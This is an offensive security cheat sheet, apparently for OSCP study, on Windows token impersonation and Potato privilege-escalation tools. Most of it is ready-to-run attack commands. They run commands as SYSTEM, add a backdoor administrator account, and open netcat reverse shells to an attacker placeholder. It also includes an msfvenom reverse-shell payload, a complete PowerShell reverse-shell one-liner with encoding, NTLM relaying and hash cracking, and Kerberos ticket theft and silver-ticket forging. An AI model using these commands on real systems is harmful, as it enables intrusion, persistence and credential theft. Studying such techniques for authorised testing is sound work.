# Windows Access Tokens & Potato Attacks

OSCP quick reference. Public notebook: use placeholders such as `<ATTACKER_IP>` and `<CA_SERVER>`. Do not add real flags, passwords, hosts, or client data. Authorized testing and labs only.

## 1. Check First

```cmd
whoami /priv
whoami
systeminfo | findstr /B /C:"OS Name" /C:"OS Version"
wmic qfe list | findstr 5022282
sc query spooler
sc query AppXSvc
sc query RasMan
sc query Schedule
query session
icacls C:\Windows\Temp\
```

- Has `SeImpersonatePrivilege` or `SeAssignPrimaryTokenPrivilege` → use a Potato tool (common on IIS AppPool, MSSQL, and service accounts).
- No `SeImpersonate` → `LocalPotato` (KB5022282 missing) or `CertPotato` (ADCS + Machine template).
- Upload tools to `C:\Windows\Temp\`. Test with `whoami` before you add an account or run a shell.
- Meterpreter token theft: `load incognito` → `list_tokens -u` → `impersonate_token ATTACKDEFENSE\\Administrator` → `getuid`. Delegate tokens = interactive (console/RDP); impersonate tokens = non-interactive (network drives, logon scripts).

## 2. Pick a Tool

```text
whoami /priv
├─ No SeImpersonate
│  ├─ KB5022282 missing → LocalPotato
│  ├─ ADCS + Machine template → CertPotato
│  └─ Else → other privesc
└─ SeImpersonate
   ├─ Win7–10 ≤1803 / 2016 → JuicyPotato, PrintSpoofer, EfsPotato
   ├─ Win10 ≥1809 / 2019 → GodPotato → PrintSpoofer → EfsPotato/PetitPotato → RoguePotato
   ├─ Server 2022 / Win11 → GodPotato → PrintSpoofer → SigmaPotato → PrintNotifyPotato → RasManPotato
   ├─ Desktop Win10/11 → AppxPotato
   ├─ Domain + ADCS HTTP → ADCSCoercePotato
   ├─ Already SYSTEM + user session → RemotePotato0
   └─ Unknown/hardened → MultiPotato or SweetPotato
```

Fallbacks: Spooler stopped → PrintNotifyPotato, EfsPotato/PetitPotato, RasManPotato. Local RPC/NTLM blocked → SigmaPotato/MultiPotato. Target can reach attacker → RoguePotato.

## 3. Modern Tools

### GodPotato — Win10 1809+, Server 2019/2022, Win11
DCOM/RPC NTLM reflection. `-cmd` runs the command as SYSTEM.
```cmd
GodPotato.exe -cmd "cmd /c whoami"
GodPotato.exe -cmd "cmd /c net user hacker Pass@123 /add && net localgroup administrators hacker /add"
GodPotato.exe -cmd "cmd /c C:\Windows\Temp\shell.exe"
```

### PrintSpoofer — Spooler running
Fake named pipe + Spooler SYSTEM token. `-c` = command, `-i` = interactive.
```cmd
PrintSpoofer.exe -c "whoami"
PrintSpoofer.exe -i -c cmd.exe
PrintSpoofer.exe -c "C:\Windows\Temp\shell.exe"
```
`CreateNamedPipe failed` → Spooler stopped → use PrintNotifyPotato or GodPotato.

### PrintNotifyPotato — Spooler stopped
Print Notify RPC coercion. `-c` = SYSTEM command.
```cmd
sc query spooler
PrintNotifyPotato.exe -c "whoami"
PrintNotifyPotato.exe -c "cmd /c net user hacker Pass@123 /add"
```

### EfsPotato / PetitPotato — Spooler stopped, EFS RPC open
MS-EFSR RPC coercion. EfsPotato takes a positional command; PetitPotato uses `-p`.
```cmd
EfsPotato.exe whoami
EfsPotato.exe "cmd /c net user hacker Pass@123 /add"
PetitPotato.exe -p "cmd /c whoami"
PetitPotato.exe -p "cmd /c C:\Windows\Temp\shell.exe"
```

### RasManPotato — Spooler/EFS blocked
RasMan RPC coercion. `-c` = SYSTEM command. Start RasMan first if needed.
```cmd
sc query RasMan
sc start RasMan
RasManPotato.exe -c "whoami"
RasManPotato.exe -c "cmd /c net user hacker Pass@123 /add"
```

### AppxPotato — Desktop Win10/11
AppXSvc coercion. Positional command.
```cmd
sc query AppXSvc
AppxPotato.exe "whoami"
AppxPotato.exe "cmd /c net user hacker Pass@123 /add"
```

### SigmaPotato — Patched Server 2022/Win11
Alternate RPC/COM path when GodPotato and PrintSpoofer fail. Positional command.
```cmd
SigmaPotato.exe "cmd /c whoami"
SigmaPotato.exe "cmd /c net user hacker Pass@123 /add"
```

### SweetPotato — Unsure which path works
Auto-tries Spooler, DCOM, EFS. `-a` = auto command, `-e` = engine (`EfsPotato`, `PrintSpoofer`, `DCOM`, `WinRM`, `EfsRpc`), `-p` = payload.
```cmd
SweetPotato.exe -a "whoami"
SweetPotato.exe -e EfsPotato -a "cmd /c whoami"
SweetPotato.exe -p nc.exe -a "<ATTACKER_IP> 4444 -e cmd" -e WinRM
```

### MultiPotato — Hardened/unknown, single tools fail
Tries EFSR, PetitPotam, Spooler, RasMan, SplitImpersonation. `-t *` = all triggers, `-t <name>` = one, `-p` = payload, `-c` = command, `-v` = verbose.
```cmd
MultiPotato.exe -t * -c "cmd /c whoami"
MultiPotato.exe -t * -p C:\Windows\Temp\shell.exe -v
MultiPotato.exe -t EfsPotato -p C:\Windows\Temp\shell.exe
```

### ADCSCoercePotato — Domain + ADCS HTTP
HTTP NTLM from SYSTEM via `/certsrv/`, relayed locally. `-t` = CA, `-c` = SYSTEM command.
```cmd
whoami /fqdn
certutil -config - -ping
curl -v http://<CA_SERVER>/certsrv/
ADCSCoercePotato.exe -t <CA_SERVER> -c "cmd /c whoami"
ADCSCoercePotato.exe -t <CA_SERVER> -c "cmd /c net user hacker Pass@123 /add"
```
A `401` NTLM prompt from `/certsrv/` confirms the surface (same weakness as ESC8).

## 4. DCOM / Legacy / Other

### RottenPotato — Win7/Server 2008 only (patched)
```cmd
RottenPotato.exe -t * -p C:\Windows\System32\cmd.exe
```

### JuicyPotato — Win7–10 ≤1803, Server 2008/2012/2016
`-c` = OS-specific SYSTEM CLSID, `-l` = port, `-p`/`-a` = program/args, `-t *` = both token APIs. Find CLSIDs with `GetCLSID.ps1` or the repo.
```cmd
JuicyPotato.exe -t * -p cmd.exe -a "/c whoami" -l 9999 -c {CLSID}
JuicyPotato.exe -t * -p C:\Windows\Temp\shell.exe -l 9999 -c {CLSID}
JuicyPotato.exe -l 1337 -p C:\shell.exe -c {e60687f7-01a1-40aa-86ac-db1cbf673334} -t *
```

### JuicyPotatoNG — JuicyPotato CLSIDs patched
Kerberos DCOM / `LogonUser` type 9. `-p` = program, `-t *` = both token APIs, `-l` = port.
```cmd
JuicyPotatoNG.exe -p C:\Windows\System32\cmd.exe -t * -l 1337
```

### RoguePotato — Target can reach attacker
OXID resolver coercion. `-r` = attacker, `-e` = SYSTEM command, `-l` = local listener. TCP 135 must be reachable.
```bash
socat tcp-listen:135,reuseaddr,fork tcp:<VICTIM_IP>:9999
```
```cmd
RoguePotato.exe -r <ATTACKER_IP> -e "cmd /c whoami" -l 9999
RoguePotato.exe -r <ATTACKER_IP> -e "C:\Windows\Temp\shell.exe" -l 9999
```

### CandyPotato — Win10/Server 2019+ partial DCOM hardening
`-a` = command (auto-coerce), `-c` = optional CLSID, `-p` = payload.
```cmd
CandyPotato.exe -a "cmd /c whoami"
CandyPotato.exe -c "{CLSID}" -a whoami
CandyPotato.exe -p C:\Windows\Temp\shell.exe
```

### BravePotato — DCOM fallback when GodPotato fails
`-c` = SYSTEM command.
```cmd
BravePotato.exe -c "cmd /c whoami"
```

### DeadPotato — Task Scheduler running
`sc query Schedule` first. Positional command.
```cmd
DeadPotato.exe "whoami"
```

### CoercedPotato — Spooler disabled/hardened
MS-EFSR / MS-RPRN coercion. `-c` = command.
```cmd
CoercedPotato.exe -c whoami
CoercedPotato.exe -c "nc.exe <ATTACKER_IP> 4444 -e cmd"
```

### GenericPotato — Custom SSRF/coercion chain
Starts an HTTP or named-pipe listener; trigger it with your own coercion.
```cmd
GenericPotato.exe -e HTTP -l 8000
GenericPotato.exe -e NamedPipe -l 9999
```

## 5. No SeImpersonate / Lateral / ADCS

### LocalPotato (CVE-2023-21746) — No SeImpersonate needed
Storage Broker COM NTLM reflection. Vulnerable if KB5022282 is missing. `-i` = token mode, then command.
```cmd
whoami /priv
wmic qfe list | findstr 5022282
LocalPotato.exe -i whoami
LocalPotato.exe -i "cmd /c net user hacker Pass@123 /add"
```

### RemotePotato0 — Post-SYSTEM lateral movement
Captures NTLMv2 from another logged-in user's session (often a domain admin over RDP). `-s` = session, `-m 0` = NTLMv2, `-r`/`-x` = attacker, `-p` = fake server port.
```cmd
query session
RemotePotato0.exe -m 0 -r <ATTACKER_IP> -x <ATTACKER_IP> -p 9998 -s 1
```
```bash
responder -I eth0 -v
# or
ntlmrelayx.py -t ldap://<DC_IP> --no-http-server -smb2support
hashcat -m 5600 captured.hash /usr/share/wordlists/rockyou.txt
```

### CertPotato (ADCS) — No SeImpersonate needed
Machine Kerberos ticket → Machine certificate → silver ticket. Not a token-impersonation Potato.
```powershell
.\Rubeus.exe tgtdeleg /nowrap
```
```bash
echo "<base64_ticket>" | base64 -d > ticket.kirbi
impacket-ticketConverter ticket.kirbi ticket.ccache
export KRB5CCNAME=ticket.ccache
certipy req -k -target <CA_HOST> -ca <CA_NAME> -template Machine
certipy auth -pfx machine.pfx -no-save
impacket-ticketer -domain corp.local -domain-sid <SID> -spn "cifs/machine" -nthash <MACHINE_HASH> administrator
```

### Historical (patched)
- **Hot Potato (2016):** NBNS/WPAD spoof + HTTP→SMB relay; MS16-075.
- **LonelyPotato (2017):** RottenPotato logic without Meterpreter (`CreateProcessAsUser`).

## 6. Payloads and Cleanup

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<ATTACKER_IP> LPORT=4444 -f exe -o shell.exe
```

```powershell
$c=New-Object Net.Sockets.TCPClient('<IP>',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length))-ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$sb=([text.encoding]::ASCII).GetBytes($r);$s.Write($sb,0,$sb.Length)}
```

```bash
echo -n '<PS_ONE_LINER>' | iconv -t UTF-16LE | base64 -w 0
```

Confirm SYSTEM with `whoami` and `whoami /priv`. Then remove added users, uploaded binaries, listeners, and changed files.

## References

- Yggdrasil — *Potato Privilege Escalation Techniques* (17 Sep 2026)
- [sn0x notes — Potato Attacks](https://sn0xs-organization.gitbook.io/notes/red-team-notes/windows-privilege-escalation/potato-attacks)

### Tool Repositories

| Tool | Repository |
|---|---|
| RottenPotato | https://github.com/foxglovesec/RottenPotato |
| JuicyPotato / CLSIDs | https://github.com/ohpe/juicy-potato |
| RoguePotato | https://github.com/antonioCoco/RoguePotato |
| RemotePotato0 | https://github.com/antonioCoco/RemotePotato0 |
| PrintSpoofer | https://github.com/itm4n/PrintSpoofer |
| SweetPotato | https://github.com/CCob/SweetPotato |
| GodPotato | https://github.com/BeichenDream/GodPotato |
| EfsPotato | https://github.com/zcgonvh/EfsPotato |
| LocalPotato | https://github.com/decoder-it/LocalPotato |
| MultiPotato | https://github.com/S3cur3Th1sSh1t/MultiPotato |
| GenericPotato | https://github.com/micahvandeusen/GenericPotato |
| ADCSCoercePotato | https://github.com/decoder-it/adcscoercepotato |
| PetitPotam (original) | https://github.com/topotam/PetitPotam |
